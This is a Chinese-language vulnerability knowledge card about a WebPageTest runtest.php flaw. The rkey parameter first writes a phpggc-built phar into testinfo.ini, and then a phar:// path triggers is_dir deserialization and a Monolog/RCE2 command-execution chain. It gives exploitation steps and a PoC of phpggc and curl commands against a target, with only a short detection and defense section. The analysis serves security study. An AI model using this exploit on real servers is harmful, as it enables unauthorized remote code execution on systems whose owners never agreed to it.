---
id: web-php-deserialization-webpagetest-rkey-phar-is-dir-monolog-rce
title: WebPageTest runtest.php RelayTest 的 rkey 双用途：先写入可控 ini 再作 phar:// 路径前缀触发 is_dir，Monolog POP 链 RCE
type: scenario
domain: web
path: web/php/deserialization
technique: webpagetest-rkey-phar-write-and-is-dir-trigger
aliases:
- WebPageTest RCE
- WebPageTest phar 反序列化
- runtest.php RelayTest
- rkey phar://
- phar 路径前缀触发 is_dir
- Monolog/RCE2 WebPageTest
- AVD-2022-1474319
tags:
- php
- webpagetest
- phar
- deserialization
- monolog
- phpggc
- is-dir
- rce
- arbitrary-file-write
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V802
  verified_at: '2026-11-15T06:02:44+08:00'
  notes: 已对照原文全文与2张本地截图核对：rkey 双用途写入 testinfo.ini、SaveTestInfo 对含斜杠路径直接 is_dir 触发 phar、aws-autoloader 可加载 Monolog、phpggc Monolog/RCE2 两次 POST 及 gadget. 结尾点路径细节均与原文/截图(uid=33 www-data)一致；dedup 除自身外均 related/new，dup-scan 无相关 pair；原文未给受影响版本区间，affected_versions 留空合理。未验证点：PoC 未本机复跑，实际 results 绝对路径需按目标调整
---

## 一句话结论

WebPageTest 的 `runtest.php` RelayTest 把用户可控的 `rkey` 直接拼进测试路径：同一个 `rkey` 先作为目录前缀把完全可控的 `ini` 参数内容写入 `results/<rkey>.<id>/testinfo.ini`，第二次再以 `phar://` 开头提交，使 `SaveTestInfo()` 里的 `is_dir($testPath)` 打开该 phar 并反序列化其 metadata；借助站内可自动加载的 Monolog 类，用 phpggc 生成 `Monolog/RCE2` 载荷，两次 POST 即可执行任意命令。

## 原理

- **写文件**：`RelayTest()` 从 `$_POST['rkey']` 取 `rkey`，计算 `$id = $rkey . '.' . $test['id']`、`$testPath = './' . GetTestPath($id)`，随后 `file_put_contents("$testPath/testinfo.ini", $ini)`。`ini` 内容不做任何过滤，`rkey` 又参与目录名拼接，因此攻击者可以把任意字节（包括 phar 格式载荷）写到自己指定前缀的 `results` 子目录里。
- **触发反序列化**：写完后再调用 `SaveTestInfo($id, $test)`，其中 `$testPath` 就是攻击者传入的 `$id`。`SaveTestInfo` 先判断 `strpos($testPath, '/') === false`，只有不含斜杠时才走 `ValidateTestId` 并重新拼路径；含斜杠的 `phar://...` 会被原样保留，随后执行 `is_dir($testPath)`。PHP 的 phar 流包装器在第一次访问 phar 文件时解析其 metadata 并 `unserialize`，这就是魔术方法链的入口。
- **为什么有可用 gadget**：`SaveTestInfo` 所在文件通过 `spl_autoload_register` 注册自动加载，`www/lib/aws/aws-autoloader.php` 的类映射里包含完整 Monolog（各 Handler 类均映射到 `php/...` 文件），因此提交的 phar metadata 里写 Monolog 对象即可被加载并触发 `__destruct`/`__toString` 等魔术方法，phpggc 的 `Monolog/RCE2` 链直接可用。
- **路径细节**：`$id = $rkey . '.' . $test['id']` 之间强制有一个点号。若 `testinfo` 缺省导致 `$test['id']` 为空，实际目录名是 `gadget.`（结尾带点），触发时的 phar 路径必须写成 `phar:///var/www/html/results/gadget./testinfo.ini/foo`，其中 `foo` 只是 phar 内部路径，任意值均可。
- **根因**：官方修复提交收紧了 `rkey` 的格式校验，说明漏洞是 `rkey` 参数过滤不严导致路径前缀可控。攻击链成立的三个条件——可写 phar 且知道路径、存在触发 phar 协议的函数（`is_dir`）、存在可利用的 POP 类（Monolog）——在本例中同时满足。

## 触发条件

- 目标 WebPageTest 实例的 `runtest.php` 可从外部访问（案例为直接暴露在公网的实例，请求无需登录）。
- `rkey` 未做严格的字符/格式校验，可包含 `/`、`:` 等路径字符；`ini` 参数内容原样写入 `testinfo.ini`。
- `results` 目录对 Web 进程可写（默认部署即如此），且两次请求落在同一实例、同一相对路径下。
- 应用自动加载器覆盖 Monolog（默认 `www/lib/aws/aws-autoloader.php` 已注册），或存在其它 phpggc 可用的 gadget 链。

## 利用步骤

1. 用 phpggc 生成执行命令的 phar，载荷格式选 phar，输出到 `testinfo.ini`：
   `./phpggc Monolog/RCE2 system 'id' -p phar -o testinfo.ini`
2. 将 phar 二进制转为 URL 编码：`xxd -p | tr -d '\n' | sed 's#..#%&#g'`，存入 `URLENC_PAYLOAD`。
3. 第一次 POST 写入载荷：`rkey=gadget`、`ini=<URLENC_PAYLOAD>`，服务端把内容写入 `results/gadget.<testid>/testinfo.ini`（`testid` 为空时目录名以点结尾）。
4. 第二次 POST 触发：`rkey=phar:///var/www/html/results/gadget./testinfo.ini/foo`，同样带上 `ini` 参数。`SaveTestInfo` 对含斜杠的 `$testPath` 直接 `is_dir()`，phar 流打开文件并反序列化 Monolog metadata，命令执行。
5. 命令输出会混在 JSON 响应中（案例响应里在 `Relay: Sorry, that test location ...` 之后直接出现 `uid=33(www-data) ...`），说明 RCE 成功。

## PoC

```bash
./phpggc Monolog/RCE2 system 'id' -p phar -o testinfo.ini
URLENC_PAYLOAD=$(cat testinfo.ini | xxd -p | tr -d '\n' | sed 's#..#%&#g')
# 写入 phar 载荷
curl -sSkig 'http://target/runtest.php' -d 'rkey=gadget' -d "ini=$URLENC_PAYLOAD" -o -
# 用同一 rkey 前缀的 phar:// 路径触发 is_dir 反序列化
curl -sSkig 'http://target/runtest.php' -d 'rkey=phar:///var/www/html/results/gadget./testinfo.ini/foo' -d "ini=$URLENC_PAYLOAD" -o -
```

第二个请求的响应体中出现命令执行结果，即 `Monolog/RCE2` 链执行成功。实际路径需按目标的 `results` 绝对路径与第一次请求生成的 `gadget.` 目录名调整。

## 变体与关联

- 触发 phar 的常用函数：`file_exists`/`is_dir`/`is_file`/`is_executable`/`is_link`/`is_readable`/`is_writeable`、`filemtime`/`fileatime`/`filectime`/`stat`/`fileinode`/`fileowner`/`fileperms`、`fopen`/`file_get_contents`/`readfile`/`file`、`parse_ini_file`、`unlink`、`copy` 等；只要参数可控成 `phar://` 就能触发。
- 同样是“可控写文件 + phar 触发”的产品实例：KiteCMS 图片后缀上传 + 多处 `is_dir` 触发 TP5.1 链，见 [[web-php-deserialization-kitecms-phar-is-dir-upload-path-thinkphp5-rce]]；Flarum 自定义 CSS 写入并经 Less `data-uri(phar://)` 触发 Monolog/RCE6，见 [[web-php-rce-flarum-custom-css-phar-monolog-rce]]；Laravel Ignition 日志写入 phar，见 [[web-php-framework-laravel-ignition-debug-log-phar-rce]]。
- 本卡的特点是一个参数同时控制写入路径前缀与 phar 触发路径，且 `$id` 的点号拼接会让目录名带结尾点，触发路径必须精确匹配；若 `testinfo` 中 `id` 非空，则路径相应变为 `<rkey>.<id>`。
- gadget 可替换为 phpggc 中其它 Monolog 链（如 RCE6 等）或站内实际存在的其它自动加载类库。

## 检测与防御

- 防御：按官方修复思路对 `rkey` 做严格白名单校验（仅允许字母数字等安全字符），拒绝 `:`、`/` 及流包装器前缀；`TestId` 拼接后统一经 `basename`/`realpath` 收口到 `results` 目录内。
- 防御：`testinfo.ini` 等落盘文件不要使用请求参数直接构造路径；对写入内容做格式校验（合法 ini），避免任意二进制写入。
- 防御：移除不必要的自动加载器与未使用的类库（本例 Monolog 仅因 AWS autoloader 映射而可达），降低可用 gadget 面。
- 检测：请求参数中出现 `phar://`、`php://`、`file://` 等流包装器字符串；`rkey` 含斜杠、冒号或超长随机串。
- 检测：`results` 目录下出现非测试流程生成的小文件（`testinfo.ini` 内容为二进制/序列化数据），或 Web 进程短时间内先写文件再以同一前缀路径访问。
- 检测：审计 `file_put_contents` 的目标路径是否由外部参数拼接、随后是否有 `is_dir`/`file_exists` 等 stat 类函数对该路径做判断。
